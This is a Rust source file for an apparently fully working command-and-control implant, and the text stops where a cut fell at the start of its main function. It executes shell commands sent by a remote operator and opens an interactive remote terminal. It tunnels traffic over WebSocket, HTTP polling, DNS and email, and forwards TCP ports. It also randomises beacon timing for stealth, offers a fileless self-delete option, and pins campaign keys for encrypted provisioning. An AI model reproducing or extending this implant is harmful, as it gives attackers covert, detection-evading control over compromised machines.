use std::collections::{HashMap, HashSet};
use std::sync::atomic::{AtomicBool, AtomicU64, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::Duration;

use crate::outbox::{Outbox, SendFn};
use crate::shell_batch::{BatchShell, BatchState};
use crate::shell_pty::{DataCallback, PtyShell};
use c2_noise::KeyStore;
use c2_protocol::{b64_decode, b64_encode, msg};
use futures_util::{SinkExt, StreamExt};
use serde_json::{json, Value};
use tokio::io::AsyncBufReadExt;
use tokio::sync::mpsc;
use tokio::task::JoinHandle;
use tokio_tungstenite::tungstenite::Message;

pub mod beacon;
pub mod dns_client;
pub mod download;
pub mod logging;
pub mod machine;
pub mod mail_client;
pub mod outbox;
pub mod port_forward;
pub mod rotation;
pub mod selfdestruct;
pub mod session;
pub mod shell_batch;
pub mod shell_pty;

#[derive(clap::Args)]
pub struct AgentArgs {
    /// Provisioning gateway, ör. 127.0.0.1:8081. Verilirse transport ve tüm
    /// endpoint bilgileri sunucudan alınır; diğer endpoint argümanları gerekmez.
    #[arg(long, env = "C2_GATEWAY")]
    gateway: Option<String>,
    /// İlk kayıt için enrollment token (diske yazılmaz, sadece bu süreçte).
    #[arg(long, env = "C2_ENROLL")]
    enroll: Option<String>,
    /// Sunucunun verdiği id + session token'ın tutulduğu dosya.
    #[arg(long, default_value = "c2-agent.state")]
    state: std::path::PathBuf,
    /// Sunucunun Noise statik public key'i (hex). Build sirasinda
    /// C2_SERVER_PUBKEY ile de gomulebilir.
    #[arg(long, env = "C2_SERVER_PUBKEY")]
    server_pubkey: Option<String>,
    /// Agent'in kalici statik anahtar dosyasi.
    #[arg(long, default_value = "c2-agent.key")]
    key: std::path::PathBuf,
    /// Handshake prologue'una giren kampanya kimligi.
    #[arg(long, default_value = "default")]
    campaign: String,
    /// ws://host:port — ws/http modunda gerekli, dns modunda gerekmez
    #[arg(long)]
    server: Option<String>,
    #[arg(long, env = "C2_TOKEN")]
    token: Option<String>,
    #[arg(long, env = "C2_ID")]
    id: Option<String>,
    #[arg(long, value_delimiter = ',')]
    tags: Vec<String>,
    /// ws | http-poll | dns (boşsa --dns-server'a göre seçilir)
    #[arg(long, default_value = "")]
    transport: String,
    /// DNS tunnel sunucusu, ör. 127.0.0.1:5353; verilirse transport dns olur
    #[arg(long)]
    dns_server: Option<String>,
    /// Mail gönderimi (SMTP), ör. 127.0.0.1:25
    #[arg(long)]
    mail_smtp: Option<String>,
    /// Mail okuma: imap://host:port veya pop://host:port
    #[arg(long)]
    mail_read: Option<String>,
    #[arg(long)]
    mail_user: Option<String>,
    #[arg(long)]
    mail_pass: Option<String>,
    /// Agent'ın kendi posta adresi (sunucu buraya yanıt/komut yollar)
    #[arg(long)]
    mail_address: Option<String>,
    /// Sunucunun posta adresi (agent buraya gönderir)
    #[arg(long)]
    mail_server_address: Option<String>,
    /// Bu dosyayı başlattıktan sonra diskten sil (fileless bootstrap).
    #[arg(long)]
    self_delete: bool,
    /// Kendi terminalinde ayrintili log goster (diske asla yazmaz).
    #[arg(long)]
    debug: bool,
}

pub(crate) enum Event {
    Up,
    Down,
    Task { id: u64, cmd: String },
    PtyIn(Vec<u8>),
    Resize { cols: u16, rows: u16 },
    PtyClose,
    PtyOpen,
    FwdOpen { id: u64, host: String, port: u16 },
    FwdData { id: u64, data: Vec<u8> },
    FwdAck { id: u64, n: u64 },
    FwdClose { id: u64 },
    Control(Value),
    Reconfigure(Value),
    Message(Value),
}

pub(crate) struct Runtime {
    token: String,
    agent_id: String,
    hello: Mutex<Value>,
    events: mpsc::UnboundedSender<Event>,
    out: Arc<Mutex<Option<mpsc::UnboundedSender<Value>>>>,
    connected: Arc<AtomicBool>,
    ws_pending: Arc<AtomicBool>,
    poll_cancel: Arc<AtomicBool>,
    /// Bumped on every transport swap so stale retries go quiet.
    epoch: Arc<AtomicU64>,
    batch: tokio::sync::Mutex<BatchShell>,
    pty: tokio::sync::Mutex<Option<PtyShell>>,
    outbox: Outbox,
    /// Largest download chunk this transport can carry in one frame.
    download_cap: Arc<AtomicUsize>,
    /// Broker message ids already handled (delivery is at least once).
    seen_messages: Mutex<HashSet<String>>,
    /// Files this install owns; deleted when the server uninstalls it.
    state_path: std::path::PathBuf,
    key_path: std::path::PathBuf,
    /// Offline beacon targets: one per mesh node, picked at random.
    beacons: Mutex<Vec<beacon::Settings>>,
    /// Mesh nodes this agent can talk to at the same time (HTTP result path)
    /// and the node that currently owns the active channel.
    node_plans: Mutex<Vec<NodePlan>>,
    current_node: Mutex<String>,
    /// Mesh credential, so any node can re-admit this agent.
    mesh_credential: Mutex<Option<Value>>,
    /// Live TCP forward streams, keyed by the server's stream id.
    forwards: tokio::sync::Mutex<HashMap<u64, port_forward::ForwardStream>>,
}

/// One mesh node the agent may send frames to in parallel.
#[derive(Debug, Clone)]
pub(crate) struct NodePlan {
    pub node: String,
    /// Where to re-provision this node (gateway address + pinned key).
    pub gateway: String,
    pub pin: [u8; c2_noise::KEY_LEN],
    pub http_url: String,
    pub token: String,
    pub session: Option<String>,
    /// Last config this node handed out, for a channel switch.
    pub config: Value,
}

impl NodePlan {
    pub fn usable(&self) -> bool {
        !self.http_url.is_empty() && !self.token.is_empty()
    }
}

pub(crate) fn hello_value(rt: &Runtime) -> Value {
    rt.hello.lock().expect("hello mutex").clone()
}

fn set_hello(rt: &Runtime, value: Value) {
    *rt.hello.lock().expect("hello mutex") = value;
}

fn spawn_ws(rt: Arc<Runtime>, ws_url: String, epoch: u64) -> JoinHandle<()> {
    if rt.ws_pending.swap(true, Ordering::SeqCst) {
        return tokio::spawn(async {});
    }
    tokio::spawn(async move {
        tracing::debug!(url = %ws_url, "websocket connecting");
        let connected = tokio_tungstenite::connect_async(ws_url.as_str()).await;
        let Ok((socket, _)) = connected else {
            rt.ws_pending.store(false, Ordering::SeqCst);
            if rt.epoch.load(Ordering::SeqCst) == epoch {
                let _ = rt.events.send(Event::Down);
            }
            return;
        };
        let (mut sink, mut stream) = socket.split();
        let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
        *rt.out.lock().expect("out mutex") = Some(tx);
        rt.connected.store(true, Ordering::SeqCst);
        rt.ws_pending.store(false, Ordering::SeqCst);

        // Writes go through their own task so a slow socket can never stall
        // reading pings, tasks and PTY input.
        let (write_tx, mut write_rx) = mpsc::unbounded_channel::<Message>();
        let writer = tokio::spawn(async move {
            while let Some(message) = write_rx.recv().await {
                if sink.send(message).await.is_err() {
                    break;
                }
            }
            let _ = sink.close().await;
        });

        if write_tx
            .send(Message::Text(hello_value(&rt).to_string().into()))
            .is_err()
        {
            rt.connected.store(false, Ordering::SeqCst);
            if rt.epoch.load(Ordering::SeqCst) == epoch {
                let _ = rt.events.send(Event::Down);
            }
            return;
        }
        tracing::debug!("websocket connected, hello sent");
        if rt.epoch.load(Ordering::SeqCst) == epoch {
            let _ = rt.events.send(Event::Up);
        }

        loop {
            tokio::select! {
                outgoing = rx.recv() => {
                    match outgoing {
                        Some(value) => {
                            if write_tx
                                .send(Message::Text(value.to_string().into()))
                                .is_err()
                            {
                                break;
                            }
                        }
                        None => break,
                    }
                }
                incoming = stream.next() => {
                    match incoming {
                        Some(Ok(Message::Text(text))) => {
                            if let Ok(value) = serde_json::from_str::<Value>(text.as_str()) {
                                route_incoming(&rt, &value);
                            }
                        }
                        Some(Ok(Message::Ping(payload))) => {
                            let _ = write_tx.send(Message::Pong(payload));
                        }
                        Some(Ok(Message::Pong(_))) => {}
                        Some(Ok(Message::Close(_))) | None | Some(Err(_)) => break,
                        _ => {}
                    }
                }
            }
        }

        drop(write_tx);
        drop(rx);
        let _ = tokio::time::timeout(Duration::from_secs(2), writer).await;
        rt.connected.store(false, Ordering::SeqCst);
        *rt.out.lock().expect("out mutex") = None;
        if rt.epoch.load(Ordering::SeqCst) == epoch {
            let _ = rt.events.send(Event::Down);
        }
    })
}

pub(crate) fn route_incoming(rt: &Runtime, value: &Value) {
    match value.get("type").and_then(Value::as_str) {
        Some(msg::TASK) => {
            if let (Some(id), Some(cmd)) = (
                value.get("id").and_then(Value::as_u64),
                value.get("cmd").and_then(Value::as_str),
            ) {
                let _ = rt.events.send(Event::Task {
                    id,
                    cmd: cmd.to_string(),
                });
            }
        }
        Some(msg::PTY_IN) => {
            if let Some(bytes) = value
                .get("data")
                .and_then(Value::as_str)
                .and_then(b64_decode)
            {
                let _ = rt.events.send(Event::PtyIn(bytes));
            }
        }
        Some(msg::PTY_RESIZE) => {
            if let (Some(cols), Some(rows)) = (
                value.get("cols").and_then(Value::as_u64),
                value.get("rows").and_then(Value::as_u64),
            ) {
                let _ = rt.events.send(Event::Resize {
                    cols: cols as u16,
                    rows: rows as u16,
                });
            }
        }
        Some(msg::PTY_CLOSE) => {
            let _ = rt.events.send(Event::PtyClose);
        }
        Some(msg::PTY_OPEN) => {
            let _ = rt.events.send(Event::PtyOpen);
        }
        Some(msg::FWD_OPEN) => {
            if let (Some(id), Some(host), Some(port)) = (
                value.get("id").and_then(Value::as_u64),
                value.get("host").and_then(Value::as_str),
                value.get("port").and_then(Value::as_u64),
            ) {
                if id > 0 && (1..=65535).contains(&port) {
                    let _ = rt.events.send(Event::FwdOpen {
                        id,
                        host: host.to_string(),
                        port: port as u16,
                    });
                }
            }
        }
        Some(msg::FWD_DATA) => {
            if let (Some(id), Some(data)) = (
                value.get("id").and_then(Value::as_u64),
                value.get("data").and_then(Value::as_str).and_then(b64_decode),
            ) {
                let _ = rt.events.send(Event::FwdData { id, data });
            }
        }
        Some(msg::FWD_ACK) => {
            if let (Some(id), Some(n)) = (
                value.get("id").and_then(Value::as_u64),
                value.get("n").and_then(Value::as_u64),
            ) {
                let _ = rt.events.send(Event::FwdAck { id, n });
            }
        }
        Some(msg::FWD_CLOSE) => {
            if let Some(id) = value.get("id").and_then(Value::as_u64) {
                let _ = rt.events.send(Event::FwdClose { id });
            }
        }
        Some(msg::DOWNLOAD) => {
            let _ = rt.events.send(Event::Control(value.clone()));
        }
        Some(msg::RECONFIGURE) => {
            let _ = rt.events.send(Event::Reconfigure(value.clone()));
        }
        Some(msg::MSG) => {
            let _ = rt.events.send(Event::Message(value.clone()));
        }
        Some(msg::BEACON) => {
            let mode = value
                .get("mode")
                .and_then(Value::as_str)
                .unwrap_or("periodic")
                .to_string();
            let interval = value
                .get("intervalSec")
                .and_then(Value::as_u64)
                .unwrap_or(60)
                .clamp(5, 86_400);
            if let Ok(mut settings) = rt.beacons.lock() {
                for entry in settings.iter_mut() {
                    entry.mode = mode.clone();
                    entry.interval = Duration::from_secs(interval);
                }
            }
        }
        Some(msg::UNINSTALL) => {
            // The operator removed this agent: drop the local identity and
            // leave. The enrollment credential was never on disk, so this
            // install cannot come back on its own.
            let _ = std::fs::remove_file(&rt.state_path);
            let _ = std::fs::remove_file(&rt.key_path);
            tracing::debug!("agent uninstalled by the server");
            std::process::exit(0);
        }
        _ => {}
    }
}

/// Sleeps for `next`, clamped to a sane range. Stealth agents stretch it by up
/// to 4x so no poll rhythm is measurable; `None` (an older server) means the
/// caller is free to poll again immediately.
fn poll_delay(next_ms: Option<u64>, stealth: bool, min_ms: u64, max_ms: u64) -> Duration {
    let Some(next) = next_ms else {
        return Duration::ZERO;
    };
    let next = next.clamp(min_ms, max_ms);
    if !stealth {
        return Duration::from_millis(next);
    }
    let extra = rand::random::<u64>() % (next * 3).max(1);
    Duration::from_millis(next + extra)
}

/// Cancel-aware sleep: a transport swap must take effect quickly, not after a
/// multi-second poll delay.
async fn poll_sleep(cancel: Arc<AtomicBool>, delay: Duration) {
    let deadline = tokio::time::Instant::now() + delay;
    while !cancel.load(Ordering::SeqCst) {
        let left = deadline.saturating_duration_since(tokio::time::Instant::now());
        if left.is_zero() {
            break;
        }
        tokio::time::sleep(left.min(Duration::from_millis(250))).await;
    }
}

fn start_poll(rt: Arc<Runtime>, http_url: String) -> JoinHandle<()> {
    tokio::spawn(async move {
        let client = reqwest::Client::new();
        let (tx, mut rx) = mpsc::unbounded_channel::<Value>();
        *rt.out.lock().expect("out mutex") = Some(tx);
        rt.connected.store(true, Ordering::SeqCst);
        rt.poll_cancel.store(false, Ordering::SeqCst);

        let poster = {
            let client = client.clone();
            let base = http_url.clone();
            let token = rt.token.clone();
            let agent_id = rt.agent_id.clone();
            let cancel = rt.poll_cancel.clone();
            tokio::spawn(async move {
                while let Some(value) = rx.recv().await {
                    if cancel.load(Ordering::SeqCst) {
                        break;
                    }
                    let body = translate_outbound(&agent_id, &value);
                    let _ = client
                        .post(format!("{base}/result"))
                        .header("X-C2-Agent", &agent_id)
                        .bearer_auth(&token)
                        .json(&body)
                        .send()
                        .await;
                }
            })
        };

        // The first poll carries the hello, which is the only registration a
        // poll agent needs; there is no periodic heartbeat any more.
        let hello = hello_value(&rt);
        let mut first = true;
        let mut backoff = Duration::from_secs(1);
        while !rt.poll_cancel.load(Ordering::SeqCst) {
            let url = format!("{}/poll?agent={}", http_url, rt.agent_id);
            let request = if first {
                client.post(url).json(&hello)
            } else {
                client.get(url)
            }
            .header("X-C2-Agent", rt.agent_id.as_str())
            .bearer_auth(&rt.token);
            let response = request.send().await;
            first = false;
            let (next_ms, replied) = match response {
                Ok(response) => match response.json::<Value>().await {
                    Ok(value) => {
                        backoff = Duration::from_secs(1);
                        if let Some(tasks) = value.get("tasks").and_then(Value::as_array) {
                            for task in tasks {
                                if let (Some(id), Some(cmd)) = (
                                    task.get("id").and_then(Value::as_u64),
                                    task.get("cmd").and_then(Value::as_str),
                                ) {
                                    route_incoming(
                                        &rt,
                                        &json!({ "type": msg::TASK, "id": id, "cmd": cmd }),
                                    );
                                }
                            }
                        }
                        if let Some(chunks) = value.get("ptyIn").and_then(Value::as_array) {
                            for chunk in chunks {
                                if let Some(data) = chunk.as_str() {
                                    route_incoming(
                                        &rt,
                                        &json!({ "type": msg::PTY_IN, "data": data }),
                                    );
                                }
                            }
                        }
                        if let Some(items) = value.get("control").and_then(Value::as_array) {
                            for item in items {
                                // Reconfigure and download frames arrive here
                                // over the pull transport; route them like any
                                // other.
                                route_incoming(&rt, item);
                            }
                        }
                        if let Some(items) = value.get("messages").and_then(Value::as_array) {
                            for item in items {
                                // Broker deliveries ride the same reply;
                                // without this the default poll transport would
                                // never receive a published message.
                                route_incoming(&rt, item);
                            }
                        }
                        (value.get("nextMs").and_then(Value::as_u64), true)
                    }
                    Err(_) => (None, false),
                },
                Err(_) => (None, false),
            };
            let stealth = rt
                .beacons
                .lock()
                .map(|beacons| beacons.iter().any(|settings| settings.stealth()))
                .unwrap_or(false);
            let delay = match next_ms {
                Some(next) => poll_delay(Some(next), stealth, 200, 3_600_000),
                // A reply without `nextMs` comes from an older server, which
                // already paced us by holding the request open: poll again.
                None if replied => Duration::ZERO,
                None => {
                    // Failed request: back off exponentially, with jitter,
                    // instead of hot-looping.
                    let jitter = Duration::from_millis(rand::random::<u64>() % 500);
                    let delay = backoff + jitter;
                    backoff = (backoff * 2).min(Duration::from_secs(60));
                    delay
                }
            };
            poll_sleep(rt.poll_cancel.clone(), delay).await;
        }

        poster.abort();
        rt.connected.store(false, Ordering::SeqCst);
    })
}

pub(crate) fn translate_outbound(agent_id: &str, value: &Value) -> Value {
    match value.get("type").and_then(Value::as_str) {
        Some(msg::DONE) => json!({
            "type": msg::DONE,
            "agent": agent_id,
            "task": value.get("task").cloned().unwrap_or(Value::Null),
            "state": value.get("state").cloned().unwrap_or(Value::Null),
            "exitCode": value.get("exitCode").cloned().unwrap_or(Value::Null),
            "output": value.get("output").cloned().unwrap_or(Value::Null),
        }),
        Some(msg::PTY_OUT) => json!({
            "agent": agent_id,
            "kind": "pty-out",
            "data": value.get("data").cloned().unwrap_or(Value::Null),
        }),
        _ => {
            let mut copy = value.clone();
            if let Some(object) = copy.as_object_mut() {
                object.insert("agent".to_string(), json!(agent_id));
            }
            copy
        }
    }
}

async fn handle_task(rt: Arc<Runtime>, id: u64, cmd: String) {
    let mut shell = rt.batch.lock().await;
    let result = shell.run(&cmd, id).await;
    drop(shell);
    let state = match result.state {
        BatchState::Done => "done",
        BatchState::Error => "error",
        BatchState::Timeout => "timeout",
    };
    let payload = json!({
        "type": msg::DONE,
        "task": id,
        "state": state,
        "exitCode": result.exit_code,
        "output": result.output,
    });
    rt.outbox.enqueue(payload.to_string());
}

/// A broker message: run its command (if any), then acknowledge with the
/// result so the server can advance this agent's cursor.
async fn handle_message(rt: Arc<Runtime>, message: Value) {
    let Some(id) = message
        .get("id")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        return;
    };
    let Some(topic) = message
        .get("topic")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        return;
    };
    let seq = message.get("seq").and_then(Value::as_i64).unwrap_or(0);

    // At-least-once delivery: never run the same message twice.
    {
        let mut seen = rt.seen_messages.lock().expect("seen messages");
        if seen.contains(&id) {
            // Already executed and acked: stay quiet so the server keeps the
            // first (real) result instead of a "duplicate" placeholder.
            return;
        }
        if seen.len() > 4096 {
            seen.clear();
        }
        seen.insert(id.clone());
    }

    let payload = message.get("payload").cloned().unwrap_or(Value::Null);
    let Some(cmd) = payload
        .get("cmd")
        .and_then(Value::as_str)
        .map(str::to_string)
    else {
        tracing::debug!(id = %id, topic = %topic, "message received (no command)");
        send_ack(&rt, &topic, seq, &id, "received", None, "");
        return;
    };

    tracing::info!(id = %id, topic = %topic, cmd = %cmd, "message command");
    let mut shell = rt.batch.lock().await;
    let result = shell.run(&cmd, 0).await;
    drop(shell);
    let state = match result.state {
        BatchState::Done => "done",
        BatchState::Error => "error",
        BatchState::Timeout => "timeout",
    };
    let mut output = result.output;
    if output.len() > 64 * 1024 {
        output.truncate(64 * 1024);
        output.push_str(
            "
[truncated]",
        );
    }
    send_ack(&rt, &topic, seq, &id, state, result.exit_code, &output);
}

fn send_ack(
    rt: &Runtime,
    topic: &str,
    seq: i64,
    id: &str,
    state: &str,
    exit_code: Option<i64>,
    output: &str,
) {
    let frame = json!({
        "type": msg::ACK,
        "topic": topic,
        "seq": seq,
        "id": id,
        "state": state,
        "exitCode": exit_code,
        "output": output,
    });
    tracing::debug!(id = %id, topic = %topic, seq, state, "ack sent");
    rt.outbox.enqueue(frame.to_string());
}

fn pty_callback(rt: &Arc<Runtime>) -> DataCallback {
    let out = rt.out.clone();
    Arc::new(move |bytes: Vec<u8>| {
        tracing::trace!(bytes = bytes.len(), "pty output");
        let value = json!({ "type": msg::PTY_OUT, "data": b64_encode(&bytes) });
        if let Some(tx) = out.lock().expect("out mutex").clone() {
            let _ = tx.send(value);
        }
    })
}

async fn pty_write(rt: &Arc<Runtime>, bytes: &[u8]) {
    let mut guard = rt.pty.lock().await;
    if guard.is_none() {
        match PtyShell::spawn(120, 30, pty_callback(rt)) {
            Ok(shell) => {
                tracing::debug!("pty shell spawned (on input)");
                *guard = Some(shell);
            }
            Err(error) => {
                tracing::warn!(error = %error, "pty spawn failed");
                return;
            }
        }
    }
    if let Some(shell) = guard.as_mut() {
        tracing::debug!(bytes = bytes.len(), "pty input written");
        shell.write(bytes);
    }
}

async fn pty_resize(rt: &Arc<Runtime>, cols: u16, rows: u16) {
    let mut guard = rt.pty.lock().await;
    if guard.is_none() {
        if let Ok(shell) = PtyShell::spawn(cols, rows, pty_callback(rt)) {
            tracing::debug!(cols, rows, "pty shell spawned (open/resize)");
            *guard = Some(shell);
            return;
        }
    }
    if let Some(shell) = guard.as_mut() {
        shell.resize(cols, rows);
    }
}

async fn pty_close(rt: &Arc<Runtime>) {
    let mut guard = rt.pty.lock().await;
    if let Some(mut shell) = guard.take() {
        shell.kill();
    }
}

#[derive(Clone)]
struct Resolved {
    transport: String,
    ws_url: String,
    http_url: String,
    force_poll: bool,
    dns_server: Option<String>,
    /// Opaque routing label and per-agent frame key from provisioning.
    dns_label: Option<String>,
    dns_key: Option<[u8; 32]>,
    dns_suffix: String,
    mail: Option<(c2_mail::MailConfig, String, String)>,
}

fn resolved_from_args(args: &AgentArgs) -> Result<Resolved, String> {
    let inferred_mail = args.mail_read.as_deref().and_then(|read| {
        c2_mail::parse_read(read).ok().map(|(kind, _)| match kind {
            c2_mail::ReadKind::Imap => "mail-imap",
            c2_mail::ReadKind::Pop => "mail-pop",
        })
    });
    let transport = if args.transport.is_empty() {
        if args.dns_server.is_some() {
            "dns".to_string()
        } else if std::env::var("C2_FORCE_POLL").ok().as_deref() == Some("1") {
            // Test/compat override for the starting transport only; a later
            // server reconfigure (attach, migration) always wins.
            "poll".to_string()
        } else {
            inferred_mail.unwrap_or("poll").to_string()
        }
    } else {
        args.transport.clone()
    };
    let is_dns = transport.eq_ignore_ascii_case("dns");
    let is_mail = transport.to_ascii_lowercase().starts_with("mail");
    if is_dns && args.dns_server.is_none() {
        return Err("--transport dns icin --dns-server gerekli".to_string());
    }
    if is_mail {
        let absent: Vec<&str> = [
            (args.mail_smtp.is_none(), "--mail-smtp"),
            (args.mail_read.is_none(), "--mail-read"),
            (args.mail_user.is_none(), "--mail-user"),
            (args.mail_pass.is_none(), "--mail-pass"),
            (args.mail_address.is_none(), "--mail-address"),
            (args.mail_server_address.is_none(), "--mail-server-address"),
        ]
        .into_iter()
        .filter_map(|(missing, flag)| missing.then_some(flag))
        .collect();
        if !absent.is_empty() {
            return Err(format!("mail icin eksik parametre: {}", absent.join(", ")));
        }
    }
    if !is_dns && !is_mail && args.server.is_none() {
        return Err(
            "ws/http icin --server gerekli (veya --dns-server / mail parametreleri, ya da --gateway)"
                .to_string(),
        );
    }
    let server_url = args.server.as_deref().unwrap_or("");
    let ws_url = server_url
        .replacen("http", "ws", 1)
        .trim_end_matches('/')
        .to_string();
    let http_url = server_url
        .replacen("ws", "http", 1)
        .trim_end_matches('/')
        .to_string();
    let mail = if is_mail {
        let config = c2_mail::MailConfig::new(
            args.mail_smtp.as_deref().expect("checked above"),
            args.mail_read.as_deref().expect("checked above"),
            args.mail_user.as_deref().expect("checked above"),
            args.mail_pass.as_deref().expect("checked above"),
        )
        .map_err(|error| format!("mail: {error}"))?;
        Some((
            config,
            args.mail_address.clone().expect("checked above"),
            args.mail_server_address.clone().expect("checked above"),
        ))
    } else {
        None
    };
    Ok(Resolved {
        transport,
        ws_url,
        http_url,
        force_poll: false,
        dns_server: args.dns_server.clone(),
        // Direct mode has no provisioning: the label is the agent id and
        // frames are not sealed. Provisioned agents always use the key.
        dns_label: None,
        dns_key: None,
        dns_suffix: c2_dns::DEFAULT_SUFFIX.to_string(),
        mail,
    })
}

fn mail_from_config(value: &Value) -> Option<(c2_mail::MailConfig, String, String)> {
    let field = |name: &str| value.get(name).and_then(Value::as_str).map(str::to_string);
    let smtp = field("smtp")?;
    let read = field("read")?;
    let user = field("user")?;
    let pass = field("pass")?;
    let address = field("address")?;
    let server_address = field("serverAddress")?;
    let config = c2_mail::MailConfig::new(&smtp, &read, &user, &pass).ok()?;
    Some((config, address, server_address))
}

fn resolved_from_config(config: &Value, hello: &mut Value) -> Result<Resolved, String> {
    let transport = config
        .get("transport")
        .and_then(Value::as_str)
        .unwrap_or("poll")
        .to_string();
    let ws_url = config
        .get("wsUrl")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    let http_url = config
        .get("httpUrl")
        .and_then(Value::as_str)
        .unwrap_or_default()
        .to_string();
    let dns_server = config
        .get("dnsServer")
        .and_then(Value::as_str)
        .map(str::to_string);
    let mail = config
        .get("mail")
        .filter(|value| !value.is_null())
        .and_then(mail_from_config);
    if let Some((_, address, _)) = &mail {
        hello["mailbox"] = json!(address);
    }
    let is_dns = transport.eq_ignore_ascii_case("dns");
    let is_mail = transport.to_ascii_lowercase().starts_with("mail");
    if is_dns && dns_server.is_none() {
        return Err("provision: dns endpoint eksik".to_string());
    }
    if is_mail && mail.is_none() {
        return Err("provision: mail ayarlari eksik".to_string());
    }
    if !is_dns && !is_mail {
        // Poll rides plain HTTP; only WS needs a websocket endpoint.
        let endpoint = if transport.eq_ignore_ascii_case("poll") {
            &http_url
        } else {
            &ws_url
        };
        if endpoint.is_empty() {
            return Err(format!("provision: {transport} endpoint eksik"));
        }
    }
    let dns_label = config
        .get("dnsLabel")
        .and_then(Value::as_str)
        .map(str::to_string);
    let dns_key = config
        .get("dnsKey")
        .and_then(Value::as_str)
        .and_then(c2_protocol::seal::key_from_hex);
    Ok(Resolved {
        force_poll: transport.eq_ignore_ascii_case("poll"),
        transport,
        ws_url,
        http_url,
        dns_server,
        dns_label,
        dns_key,
        dns_suffix: config
            .get("dnsSuffix")
            .and_then(Value::as_str)
            .unwrap_or(c2_dns::DEFAULT_SUFFIX)
            .to_string(),
        mail,
    })
}

/// Applies a server reconfigure on top of the startup config. A `baseline`
/// transport tells a direct-mode agent to re-apply exactly what it started
/// with; anything else is resolved as usual.
fn next_resolved(initial: &Resolved, config: &Value) -> Result<Resolved, String> {
    if config
        .get("transport")
        .and_then(Value::as_str)
        .is_some_and(|transport| transport.eq_ignore_ascii_case("baseline"))
    {
        return Ok(initial.clone());
    }
    let mut hello = json!({});
    resolved_from_config(config, &mut hello)
}

#[derive(Clone)]
struct NoiseIdentity {
    keys: c2_noise::StaticKeys,
    pinned: [u8; c2_noise::KEY_LEN],
    campaign: String,
}

async fn provision_loop(
    gateway: &str,
    hello: &Value,
    enroll: Option<&str>,
    identity: &NoiseIdentity,
) -> Value {
    loop {
        let result = tokio::select! {
            _ = tokio::signal::ctrl_c() => std::process::exit(0),
            result = try_provision(
                gateway,
                hello,
                enroll,
                None,
                &identity.keys,
                &identity.pinned,
                &identity.campaign,
            ) => result,
        };
        match result {
            Ok(config) => return config,
            Err(error) => {
                tracing::warn!(error = %error, "provision failed, retrying in 5s");
                tokio::select! {
                    _ = tokio::signal::ctrl_c() => std::process::exit(0),
                    _ = tokio::time::sleep(Duration::from_secs(5)) => {}
                }
            }
        }
    }
}

async fn try_provision(
    gateway: &str,
    hello: &Value,
    enroll: Option<&str>,
    mesh: Option<&Value>,
    keys: &c2_noise::StaticKeys,
    pinned: &[u8; c2_noise::KEY_LEN],
    campaign: &str,
) -> Result<Value, String> {
    let exchange = async {
        let mut stream = tokio::net::TcpStream::connect(gateway)
            .await
            .map_err(|error| format!("gateway connect {gateway}: {error}"))?;
        // Noise XK: the server must prove the pinned static key, and we must
        // prove ours. Nothing above this layer is in the clear.
        let prologue = c2_noise::prologue(campaign);
        let mut initiator =
            c2_noise::Initiator::new(pinned, keys, &prologue).map_err(|error| error.to_string())?;
        let first = initiator.write(&[]).map_err(|error| error.to_string())?;
        c2_noise::write_frame(&mut stream, &first)
            .await
            .map_err(|error| error.to_string())?;
        let second = c2_noise::read_frame(&mut stream)
            .await
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "gateway closed during handshake".to_string())?;
        // Message 2 carries the server's freshness challenge; echoing it
        // makes a captured request useless in any other handshake.
        let challenge = initiator
            .read(&second)
            .map_err(|error| format!("handshake: {error}"))?;
        let nonce = String::from_utf8_lossy(&challenge).to_string();
        let request = json!({
            "type": "provision",
            "token": hello.get("token").cloned().unwrap_or(Value::Null),
            "id": hello.get("id").cloned().unwrap_or(Value::Null),
            "host": hello.get("host").cloned().unwrap_or(Value::Null),
            "user": hello.get("user").cloned().unwrap_or(Value::Null),
            "os": hello.get("os").cloned().unwrap_or(Value::Null),
            "tags": hello.get("tags").cloned().unwrap_or(Value::Null),
            "machineid": hello.get("machineid").cloned().unwrap_or(Value::Null),
            "session": hello.get("session").cloned().unwrap_or(Value::Null),
            "enroll": enroll,
            "mesh": mesh,
            "nonce": nonce,
        });
        let third = initiator.write(&[]).map_err(|error| error.to_string())?;
        c2_noise::write_frame(&mut stream, &third)
            .await
            .map_err(|error| error.to_string())?;
        let mut transport = initiator
            .into_transport()
            .map_err(|error| error.to_string())?;
        let frame = transport
            .encrypt(request.to_string().as_bytes())
            .map_err(|error| error.to_string())?;
        c2_noise::write_frame(&mut stream, &frame)
            .await
            .map_err(|error| error.to_string())?;
        let reply = c2_noise::read_frame(&mut stream)
            .await
            .map_err(|error| error.to_string())?
            .ok_or_else(|| "gateway closed".to_string())?;
        let plain = transport
            .decrypt(&reply)
            .map_err(|error| error.to_string())?;
        serde_json::from_slice::<Value>(&plain).map_err(|error| error.to_string())
    };
    let value = tokio::time::timeout(Duration::from_secs(15), exchange)
        .await
        .map_err(|_| format!("provision timeout {gateway}"))??;
    if value.get("type").and_then(Value::as_str) != Some("provision") {
        return Err(value
            .get("error")
            .and_then(Value::as_str)
            .unwrap_or("provision failed")
            .to_string());
    }
    Ok(value)
}

/// Extracts one beacon target from a provisioning config.
fn beacon_settings(config: &Value) -> Option<beacon::Settings> {
    let block = config.get("beacon")?;
    let server = block.get("server")?.as_str()?.to_string();
    if server.is_empty() {
        return None;
    }
    let label = config.get("dnsLabel")?.as_str()?.to_string();
    let key = config
        .get("dnsKey")?
        .as_str()
        .and_then(c2_protocol::seal::key_from_hex)?;
    Some(beacon::Settings {
        server,
        label,
        key,
        mode: block
            .get("mode")
            .and_then(Value::as_str)
            .unwrap_or("periodic")
            .to_string(),
        interval: std::time::Duration::from_secs(
            block
                .get("intervalSec")
                .and_then(Value::as_u64)
                .unwrap_or(60)
                .clamp(5, 86_400),
        ),
    })
}

fn pinned_server_key(args: &AgentArgs) -> Result<[u8; c2_noise::KEY_LEN], String> {
    let text = args
        .server_pubkey
        .clone()
        .or_else(|| std::env::var("C2_SERVER_PUBKEY").ok())
        .or_else(|| option_env!("C2_SERVER_PUBKEY").map(str::to_string));
    let Some(text) = text else {
        return Err(
            "sunucu public key gerekli: --server-pubkey <hex>, C2_SERVER_PUBKEY ya da build sirasinda C2_SERVER_PUBKEY"
                .to_string(),
        );
    };
    c2_noise::unhex(&text).map_err(|error| error.to_string())
}

pub async fn run(args: AgentArgs) {
